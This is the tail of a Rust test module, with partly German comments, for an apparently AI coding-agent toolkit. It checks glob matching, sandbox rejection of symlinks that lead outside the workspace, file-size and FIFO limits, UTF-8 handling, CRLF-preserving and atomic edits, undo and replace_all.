        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        for (path, answer) in [("scr", NO_SUCH_PATH), ("empty", "(keine Treffer)")] {
            assert_eq!(ct.grep("needle", path, "**/*", 10).unwrap(), answer);
            assert_eq!(ct.glob_files("**/*", path, 10).unwrap(), answer);
        }
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn globs_know_a_leading_dot_and_character_classes() {
        for (pattern, path, fits) in [
            ("./src/*.py", "src/a.py", true),
            ("src/./*.py", "src/a.py", true),
            ("src/[ab].py", "src/a.py", true),
            ("src/[ab].py", "src/c.py", false),
            ("src/[!ab].py", "src/c.py", true),
            ("src/[!ab].py", "src/a.py", false),
            ("*[0-9].txt", "a1b2.txt", true),
            ("*[0-9].txt", "a1b.txt", false),
            ("[]x]", "]", true),
            ("[a-]", "-", true),
            // Names with brackets, and a bracket that is never closed.
            ("app/[id]/*.ts", "app/[id]/page.ts", true),
            ("[*.txt", "[a.txt", true),
            ("[!", "[!", true),
            ("[", "a", false),
        ] {
            assert_eq!(glob_match(pattern, path), fits, "{pattern} {path}");
        }

        let dir = temp_ws("glob_class");
        let ct = CodingTools::new(dir.to_str().unwrap(), false)
            .with_protected_paths(vec!["./src/[ab].py".into()]);
        assert!(ct.ist_geschuetzt("src/a.py").is_some());
        assert!(ct.ist_geschuetzt("src/c.py").is_none());
        std::fs::remove_dir_all(&dir).ok();
    }

    /// The target of a dangling link is resolved the way the system does it.
    #[cfg(unix)]
    #[test]
    fn dangling_links_lead_where_the_system_follows_them() {
        use std::os::unix::fs::symlink;
        let base = temp_ws("dangling");
        let ws = base.join("ws");
        std::fs::create_dir_all(ws.join("sub/deep")).unwrap();
        std::fs::create_dir_all(base.join("out/deep")).unwrap();
        symlink("sub/deep", ws.join("inner")).unwrap();
        symlink(base.join("out/deep"), ws.join("outer")).unwrap();
        // `link/..` is the parent of the link's target.
        symlink("inner/../new.txt", ws.join("inside")).unwrap();
        symlink("outer/../new.txt", ws.join("outside")).unwrap();
        // Cannot be settled: below nothing, and in a circle.
        symlink("gone/../../new.txt", ws.join("unknown")).unwrap();
        symlink("circle", ws.join("circle")).unwrap();

        let ct = CodingTools::new(ws.to_str().unwrap(), false);
        for link in ["outside", "unknown", "circle"] {
            let err = ct.write_file(link, "x").unwrap_err();
            assert!(err.contains("außerhalb der Sandbox"), "{link}: {err}");
        }
        assert!(!base.join("out/new.txt").exists() && !base.join("new.txt").exists());
        ct.write_file("inside", "x").unwrap();
        assert!(ws.join("sub/new.txt").exists());
        std::fs::remove_dir_all(&base).ok();
    }

    #[test]
    fn the_largest_shell_timeout_means_no_limit() {
        let dir = temp_ws("timeout_max");
        let approve: ApproveFn = Arc::new(|_| true);
        let ct = CodingTools::with_approve(dir.to_str().unwrap(), false, approve, u64::MAX);
        let out = ct.run_shell("echo hi").unwrap();
        assert!(out.contains("hi"), "{out}");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn grep_reports_an_oversized_file_instead_of_no_matches() {
        let dir = temp_ws("grep_size");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        std::fs::File::create(dir.join("large.txt"))
            .unwrap()
            .set_len(GREP_MAX_FILE_BYTES + 1)
            .unwrap();

        let result = ct.grep("needle", "large.txt", "**/*", 10).unwrap();
        assert_eq!(result, "(Skipped files over 2 MiB: 1)");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn grep_counts_only_oversized_candidates_before_the_hit_limit() {
        let dir = temp_ws("grep_limit");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        for name in ["a.txt", "b.txt", "c.log", "z.txt"] {
            std::fs::File::create(dir.join(name))
                .unwrap()
                .set_len(GREP_MAX_FILE_BYTES + 1)
                .unwrap();
        }
        std::fs::write(dir.join("d.txt"), b"\0needle").unwrap();
        std::fs::write(dir.join("e.txt"), "needle").unwrap();

        let result = ct.grep("needle", ".", "**/*.txt", 1).unwrap();
        assert_eq!(result.lines().next(), Some("(Skipped files over 2 MiB: 2)"));
        assert!(result.contains("e.txt:1: needle"), "{result}");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn bounded_read_rejects_growth_instead_of_returning_a_prefix() {
        let exact = read_bounded_utf8(&b"abcd"[..], 4).unwrap();
        assert_eq!(exact.as_deref(), Some("abcd"));
        let mut growing = &b"abcdef"[..];
        assert!(read_bounded_utf8(&mut growing, 4).is_err());
        assert_eq!(growing, b"f");
    }

    #[test]
    fn oversized_files_are_neither_cached_nor_edited() {
        let dir = temp_ws("read_size");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        let path = dir.join("large.txt");
        std::fs::write(&path, "old").unwrap();
        let size = READ_FILE_MAX_BYTES + 1;
        std::fs::OpenOptions::new()
            .write(true)
            .open(&path)
            .unwrap()
            .set_len(size)
            .unwrap();

        assert!(ct.read_file("large.txt").is_err());
        assert!(ct.read_file_range("large.txt", None, Some(1)).is_err());
        assert!(ct.gelesen.lock().unwrap().is_empty());
        assert!(ct.edit_file("large.txt", "old", "new").is_err());
        assert_eq!(ct.checkpoint_count(), 0);
        assert_eq!(std::fs::metadata(&path).unwrap().len(), size);
        assert!(std::fs::read(&path).unwrap().starts_with(b"old"));
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn numbered_output_is_bounded_even_for_many_empty_lines() {
        let dir = temp_ws("read_lines");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        let lines = READ_FILE_MAX_BYTES as usize / 8 + 1;
        std::fs::write(dir.join("lines.txt"), "\n".repeat(lines)).unwrap();
        assert!(ct.read_file_range("lines.txt", Some(1), None).is_err());
        assert!(ct.gelesen.lock().unwrap().is_empty());
        let first = ct.read_file_range("lines.txt", None, Some(1)).unwrap();
        assert!(first.starts_with("     1\t\n"));
        std::fs::remove_dir_all(&dir).ok();
    }

    #[cfg(unix)]
    #[test]
    fn read_and_edit_reject_a_fifo_without_waiting_for_a_writer() {
        let dir = temp_ws("read_fifo");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        let status = Command::new("mkfifo")
            .arg(dir.join("pipe"))
            .status()
            .unwrap();
        assert!(status.success());

        // A regression must fail this test without hanging the test runner.
        let (tx, rx) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            assert!(ct.read_file("pipe").is_err());
            assert!(ct.read_file_range("pipe", None, Some(1)).is_err());
            assert!(ct.edit_file("pipe", "old", "new").is_err());
            tx.send(()).unwrap();
        });
        rx.recv_timeout(std::time::Duration::from_secs(5)).unwrap();
        std::fs::remove_dir_all(&dir).ok();
    }

    #[cfg(unix)]
    #[test]
    fn writing_to_a_fifo_fails_and_does_not_block_other_edits() {
        let dir = temp_ws("write_fifo");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        let status = Command::new("mkfifo").arg(dir.join("pipe")).status();
        assert!(status.unwrap().success());

        let (tx, rx) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            assert!(ct.write_file("pipe", "new").is_err());
            assert!(ct.write_file("other.txt", "new").is_ok());
            tx.send(()).unwrap();
        });
        rx.recv_timeout(std::time::Duration::from_secs(5)).unwrap();
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn invalid_utf8_is_a_soft_error_even_for_a_valid_line_range() {
        let dir = temp_ws("read_non_utf8");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        std::fs::write(dir.join("a.txt"), b"valid\nGr\xfcne\n").unwrap();

        let error = ct.read_file("a.txt").unwrap();
        assert!(error.starts_with("ERROR:") && error.contains("UTF-8"));
        assert_eq!(ct.read_file_range("a.txt", None, None).unwrap(), error);
        let first = ct.read_file_range("a.txt", Some(1), Some(1)).unwrap();
        assert_eq!(first, error);
        assert!(ct.gelesen.lock().unwrap().is_empty());
        assert!(ct.read_file("missing.txt").is_err());
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn edit_rejects_invalid_utf8_before_checkpoint_or_write() {
        let dir = temp_ws("edit_non_utf8");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        let original: &[u8] = b"old\nGr\xfcne\n";
        std::fs::write(dir.join("a.txt"), original).unwrap();

        let error = ct.edit_file("a.txt", "old", "new").unwrap();
        assert!(error.starts_with("ERROR:") && error.contains("UTF-8"));
        assert_eq!(std::fs::read(dir.join("a.txt")).unwrap(), original);
        assert_eq!(ct.checkpoint_count(), 0);
        assert!(ct.edit_file("missing.txt", "old", "new").is_err());
        std::fs::remove_dir_all(&dir).ok();
    }

    /// `edit_file` in einer CRLF-Datei: ein `old` mit `\n` wird gefunden, und
    /// die Datei behält ihre Zeilenenden — auch im eingesetzten Text.
    #[test]
    fn edit_file_ist_crlf_tolerant_und_behaelt_die_zeilenenden() {
        let dir = temp_ws("crlf");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        std::fs::write(dir.join("c.txt"), "eins\r\nzwei\r\ndrei\r\n").unwrap();

        assert!(ct
            .edit_file("c.txt", "eins\nzwei", "A\nB\nC")
            .unwrap()
            .contains("geändert"));
        assert_eq!(
            std::fs::read_to_string(dir.join("c.txt")).unwrap(),
            "A\r\nB\r\nC\r\ndrei\r\n"
        );
        // Einzeiliges `old`, mehrzeiliges `new`: keine gemischten Zeilenenden.
        ct.edit_file("c.txt", "drei", "drei\nvier").unwrap();
        assert_eq!(
            std::fs::read_to_string(dir.join("c.txt")).unwrap(),
            "A\r\nB\r\nC\r\ndrei\r\nvier\r\n"
        );
        // Eine LF-Datei bleibt LF, die Fehlermeldungen bleiben, wie sie waren.
        std::fs::write(dir.join("l.txt"), "x\ny\nx\n").unwrap();
        ct.edit_file("l.txt", "y", "y\nz").unwrap();
        assert_eq!(
            std::fs::read_to_string(dir.join("l.txt")).unwrap(),
            "x\ny\nz\nx\n"
        );
        assert!(ct
            .edit_file("l.txt", "x", "q")
            .unwrap()
            .contains("kommt 2× vor"));
        assert!(ct
            .edit_file("l.txt", "fehlt", "q")
            .unwrap()
            .contains("nicht in l.txt gefunden"));
        std::fs::remove_dir_all(&dir).ok();
    }

    /// Several edits of one file at the same time, as a model asks for them in
    /// one response: none is lost, and `/undo` takes back each of them.
    #[test]
    fn parallel_edits_of_one_file_are_all_kept() {
        let dir = temp_ws("parallel-edits");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        let file = dir.join("a.txt");
        let before = "<0>\n<1>\n<2>\n<3>\n";
        for round in 0..30 {
            std::fs::write(&file, before).unwrap();
            let start = std::sync::Barrier::new(4);
            std::thread::scope(|scope| {
                for i in 0..4 {
                    // A sub-agent works with a clone.
                    let (ct, start) = (ct.clone(), &start);
                    scope.spawn(move || {
                        start.wait();
                        let done = ct.edit_file("a.txt", &format!("<{i}>"), &format!("[{i}]"));
                        assert!(done.unwrap().contains("geändert"));
                    });
                }
            });
            let after = std::fs::read_to_string(&file).unwrap();
            assert_eq!(after, "[0]\n[1]\n[2]\n[3]\n", "round {round}");
            for _ in 0..4 {
                ct.undo_last().unwrap();
            }
            assert_eq!(std::fs::read_to_string(&file).unwrap(), before);
        }
        std::fs::remove_dir_all(&dir).ok();
    }

    /// `edit_file` schreibt atomar: keine Temp-Datei bleibt liegen, und die
    /// Rechte der Datei überleben das Ersetzen.
    #[cfg(unix)]
    #[test]
    fn edit_file_ersetzt_atomar_und_behaelt_die_rechte() {
        use std::os::unix::fs::PermissionsExt;
        let dir = temp_ws("atomar");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        std::fs::write(dir.join("s.sh"), "echo alt\n").unwrap();
        std::fs::set_permissions(dir.join("s.sh"), std::fs::Permissions::from_mode(0o755)).unwrap();

        ct.edit_file("s.sh", "alt", "neu").unwrap();
        assert_eq!(
            std::fs::read_to_string(dir.join("s.sh")).unwrap(),
            "echo neu\n"
        );
        let modus = std::fs::metadata(dir.join("s.sh"))
            .unwrap()
            .permissions()
            .mode();
        assert_eq!(modus & 0o777, 0o755);
        let dateien: Vec<_> = std::fs::read_dir(&dir).unwrap().flatten().collect();
        assert_eq!(dateien.len(), 1, "Temp-Datei blieb liegen");
        std::fs::remove_dir_all(&dir).ok();
    }

    /// `write_file` schreibt atomar wie `edit_file`: die Rechte einer
    /// bestehenden Datei bleiben, keine Temp-Datei bleibt liegen, eine neue
    /// Datei (samt Ordnern) entsteht wie bisher, und `/undo` nimmt beides zurück.
    #[cfg(unix)]
    #[test]
    fn write_file_ersetzt_atomar_und_behaelt_die_rechte() {
        use std::os::unix::fs::PermissionsExt;
        let dir = temp_ws("watomar");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        std::fs::write(dir.join("s.sh"), "echo alt\n").unwrap();
        std::fs::set_permissions(dir.join("s.sh"), std::fs::Permissions::from_mode(0o755)).unwrap();

        let out = ct.write_file("s.sh", "echo neu\n").unwrap();
        assert_eq!(out, "9 Zeichen nach s.sh geschrieben.");
        assert_eq!(
            std::fs::read_to_string(dir.join("s.sh")).unwrap(),
            "echo neu\n"
        );
        let modus = std::fs::metadata(dir.join("s.sh"))
            .unwrap()
            .permissions()
            .mode();
        assert_eq!(modus & 0o777, 0o755);

        ct.write_file("neu/tief/n.txt", "n").unwrap();
        assert_eq!(
            std::fs::read_to_string(dir.join("neu/tief/n.txt")).unwrap(),
            "n"
        );
        let namen: Vec<_> = std::fs::read_dir(&dir)
            .unwrap()
            .flatten()
            .map(|e| e.file_name())
            .collect();
        assert_eq!(namen.len(), 2, "Temp-Datei blieb liegen: {namen:?}");

        ct.undo_last();
        assert!(!dir.join("neu/tief/n.txt").exists());
        ct.undo_last();
        assert_eq!(
            std::fs::read_to_string(dir.join("s.sh")).unwrap(),
            "echo alt\n"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    /// Der Wiederholungs-Hinweis gilt je Bereich, und `bis` allein liest die
    /// ersten `bis` Zeilen.
    #[test]
    fn read_file_gedaechtnis_je_bereich_und_bis_ohne_von() {
        let dir = temp_ws("bereich");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        std::fs::write(dir.join("a.txt"), "1\n2\n3\n4\n5\n6\n").unwrap();

        let erster = ct.read_file_range("a.txt", Some(1), Some(2)).unwrap();
        assert!(!erster.contains("bereits gelesen"), "{erster}");
        let anderer = ct.read_file_range("a.txt", Some(4), Some(5)).unwrap();
        assert!(!anderer.contains("bereits gelesen"), "{anderer}");
        let nochmal = ct.read_file_range("a.txt", Some(4), Some(5)).unwrap();
        assert!(nochmal.contains("bereits gelesen"), "{nochmal}");
        // Ein Ausschnitt ist nicht die ganze Datei.
        let ganz = ct.read_file_range("a.txt", None, None).unwrap();
        assert!(!ganz.contains("bereits gelesen"), "{ganz}");

        let kopf = ct.read_file_range("a.txt", None, Some(3)).unwrap();
        assert!(kopf.contains("(Zeilen 1–3 von 6)"), "{kopf}");
        assert!(
            kopf.contains("     3\t3") && !kopf.contains("     4\t4"),
            "{kopf}"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn replace_all_rejects_oversized_output_without_mutating_the_file() {
        let dir = temp_ws("replace_all_limit");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        let path = dir.join("a.txt");
        let original = "x".repeat(4096);
        std::fs::write(&path, &original).unwrap();
        let new = "z".repeat(READ_FILE_MAX_BYTES as usize / original.len() + 1);
        let result = ct.edit_file_replace("a.txt", "x", &new, true).unwrap();
        assert!(result.starts_with("ERROR:") && result.contains("limit"));
        assert_eq!(ct.checkpoint_count(), 0);
        assert_eq!(std::fs::read_to_string(path).unwrap(), original);
        std::fs::remove_dir_all(&dir).ok();
    }

    /// `replace_all` replaces every occurrence in one call; without it a
    /// repeated `old` stays a soft error that names the way out.
    #[test]
    fn edit_file_replace_all_ersetzt_jedes_vorkommen() {
        let dir = temp_ws("replace_all");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        std::fs::write(dir.join("a.txt"), "x y x z x\n").unwrap();

        let abgelehnt = ct.edit_file_replace("a.txt", "x", "q", false).unwrap();
        assert!(abgelehnt.contains("kommt 3× vor"), "{abgelehnt}");
        assert!(abgelehnt.contains("replace_all"), "{abgelehnt}");
        assert_eq!(
            std::fs::read_to_string(dir.join("a.txt")).unwrap(),
            "x y x z x\n"
        );

        let ok = ct.edit_file_replace("a.txt", "x", "q", true).unwrap();
        assert!(ok.contains("3 occurrences"), "{ok}");
        assert_eq!(
            std::fs::read_to_string(dir.join("a.txt")).unwrap(),
            "q y q z q\n"
        );
        // One checkpoint holds the state before the edit, so an undo is complete.
        assert_eq!(ct.checkpoint_count(), 1);

        // A single hit and a miss behave as without the flag.
        assert!(ct
            .edit_file_replace("a.txt", "y", "w", true)
            .unwrap()
            .contains("geändert."));
        assert!(ct
            .edit_file_replace("a.txt", "fehlt", "w", true)
            .unwrap()
            .contains("nicht in a.txt gefunden"));
        std::fs::remove_dir_all(&dir).ok();
    }

    /// An empty `old` would match between every character: with `replace_all`
    /// it is rejected and the file stays untouched.
    #[test]
    fn edit_file_replace_all_lehnt_leeres_old_ab() {
        let dir = temp_ws("replace_all_leer");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        std::fs::write(dir.join("a.txt"), "abc\n").unwrap();

        let out = ct.edit_file_replace("a.txt", "", "-", true).unwrap();
        assert!(out.starts_with("ERROR:") && out.contains("empty"), "{out}");
        assert_eq!(std::fs::read_to_string(dir.join("a.txt")).unwrap(), "abc\n");
        std::fs::remove_dir_all(&dir).ok();
    }

    /// The CRLF tolerance holds for `replace_all` too, and the tool takes the
    /// flag as an optional boolean argument.
    #[test]
    fn edit_file_tool_nimmt_replace_all_und_behaelt_crlf() {
        let dir = temp_ws("replace_all_tool");
        let ct = CodingTools::new(dir.to_str().unwrap(), false);
        std::fs::write(dir.join("c.txt"), "a\r\nb\r\na\r\nb\r\n").unwrap();
        let mut registry = ToolRegistry::new();
        ct.register(&mut registry, Some(&["edit_file"]));

        let schema = registry
            .schemas()
            .unwrap()
            .iter()
            .find(|t| t["function"]["name"] == "edit_file")
            .expect("edit_file registered");
        let params = &schema["function"]["parameters"];
        assert_eq!(params["properties"]["replace_all"]["type"], "boolean");
        assert!(!params["required"]
            .as_array()
            .unwrap()
            .iter()
            .any(|r| r == "replace_all"));

        let out = registry
            .call(
                "edit_file",
                json!({"path": "c.txt", "old": "a\nb", "new": "x\ny", "replace_all": true}),
            )
            .unwrap();
        assert!(out.contains("2 occurrences"), "{out}");
        assert_eq!(
            std::fs::read_to_string(dir.join("c.txt")).unwrap(),
            "x\r\ny\r\nx\r\ny\r\n"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    /// #657: a program reads what `git_query` returns, so the cut for tool
    /// output does not apply.
    #[test]
    fn a_git_query_returns_more_than_a_tool_shows() {
        let dir = std::env::temp_dir().join(format!("agentkit_git_large_{}", std::process::id()));
        std::fs::remove_dir_all(&dir).ok();
        std::fs::create_dir_all(&dir).unwrap();
        let text = "0123456789abcde\n".repeat(400_000);
        assert!(output_was_cut(text.as_bytes()));
        std::fs::write(dir.join("big"), &text).unwrap();
        let coding = CodingTools::new(dir.to_str().unwrap(), false);
        let args = ["merge-file", "-p", "big", "big", "big"];
        let out = coding.git_query(&dir, &args).unwrap();
        assert!(out == text.as_bytes(), "{} bytes", out.len());
        std::fs::remove_dir_all(&dir).ok();
    }
}
